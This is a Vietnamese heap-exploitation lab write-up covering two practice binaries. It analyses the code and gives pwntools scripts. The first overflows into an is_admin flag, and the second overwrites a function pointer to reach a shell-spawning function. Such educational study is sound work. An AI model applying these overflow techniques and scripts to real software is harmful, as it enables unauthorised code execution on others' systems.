# Bài 2: Tràn biến
*Video anh Trí*: [[Heap] Bài 2: Tràn biến](https://youtu.be/Gpgbq-bzgC4)

## Phân tích code

<img width="980" height="440" alt="image" src="https://github.com/user-attachments/assets/36c660f9-2c37-49fd-8e60-290732ed845e" />

Chương trình cho phép ta nhập vào username_input và password_input bằng %s tức đến khi gặp Enter -> buffer overflow.
Nhập đúng username_input và password_input thì is_admin được set thành 1.
Sau đó có bước kiểm tra nếu is_admin == 1 thì tạo shell.

## Khai thác 
Nếu vào kiểm tra gdb thì thấy các biến như username_input thực chất chứa địa chỉ Heap. Tức dữ liệu nhập vào thực chất nằm trong Heap:

<img width="980" height="670" alt="image" src="https://github.com/user-attachments/assets/2c5435e3-9b00-498c-bd7a-b3f43f0f8a04" />

<img width="660" height="257" alt="image" src="https://github.com/user-attachments/assets/94260ab4-dbbd-4b5a-9ad3-68a710248f7e" />

Các địa chỉ trên lần lượt là vùng Heap nằm trong username_input, password_input và is_admin.
Vì có lỗ hổng buffer overflow nên ta có thể nhập tràn xuống is_admin và đưa giá trị 1 vào.

## Script python
    
    #!/usr/bin/env python3
    from pwn import * 
    context.binary=exe=ELF('./hof1',checksec=False)
    p=process(exe.path)

    payload=b'A'*0x420    
    payload+=b'\x01'    //ghi đè is_admin
    p.sendlineafter(b'Username: ',payload) //username_input
    
    p.sendlineafter(b'Password:',b'A')    //password_input
    
    p.interactive()
    
# Bài 3: Tràn biến thực thi
*Video anh Trí*: [[Heap] Bài 3: Tràn biến thực thi](https://youtu.be/-F0phvk6ORQ)

## Phân tích code

<img width="866" height="700" alt="image" src="https://github.com/user-attachments/assets/c2ac4992-c6d6-4bd1-a8fc-735c2e7e52fe" />

Chương trình cho nhập các lựa chọn tương ứng với 3 hàm: `add_cat()`, `add_dog()`, `animal_say()`.

- `add_cat()`:

<img width="657" height="307" alt="image" src="https://github.com/user-attachments/assets/5382f2de-1ac5-4fed-b979-365a1fdc3e4d" />

Mỗi phần tử trong mảng animal_list[count] được gán địa chỉ tới vùng nhớ Heap. animal_list[count]+0x208 được gán địa chỉ `cat_action()`.

Ngoài ra có lỗ hổng *buffer overflow* cho phép nhập đến khi gặp '\n'. 

- `add_dog()`: tương tự `add_cat()`

- `animal_say()`:

<img width="580" height="121" alt="image" src="https://github.com/user-attachments/assets/7d987b08-13ca-400b-b74e-d8a7f5f4fe5e" />

Tại hàm này return giá trị trả về khi thực thi  *(animal_list[a1]+0x208).

Tức nó sẽ thực thi địa chỉ bên trong chính là hàm `cat_action()` lúc nãy.

- `human_action()`:
Ta có 1 hàm tạo shell trong chương trình:

<img width="846" height="322" alt="image" src="https://github.com/user-attachments/assets/374f7fff-9034-429e-87b9-b5136f7e9e05" />

## Mitigation

<img width="732" height="263" alt="image" src="https://github.com/user-attachments/assets/395d6570-3335-4fef-a784-3d3aa6a70561" />

Vì No PIE nên địa chỉ binary tĩnh. 

## Khai thác

<img width="756" height="275" alt="image" src="https://github.com/user-attachments/assets/21add0e4-2b43-4600-a48b-a8215fc141dc" />

Vị trí chứa `cat_action` nằm dưới buffer 0x208 BYTES. 

Vì có lỗ hổng *buffer overflow* không giới hạn nên ta có thể ghi đè hàm `human_action()` vào.
Sau đó gọi `animal_say()` để chuyển hướng đến `human_action()` tạo shell.

## Script python

    #!/usr/bin/env python3
    from pwn import * 
    context.binary=exe=ELF('./hof2',checksec=False)
    p=process(exe.path)
    
    payload=b'A'*0x208
    payload+=p64(exe.sym['human_action'])
    p.sendlineafter(b'>',b'1')
    p.sendlineafter(b'Name of your new cat:',payload)
    
    p.sendlineafter(b'Its age:',b'1')
    p.sendlineafter(b'>',b'3')
    p.sendlineafter(b'Index:',b'0')
    
    p.interactive()


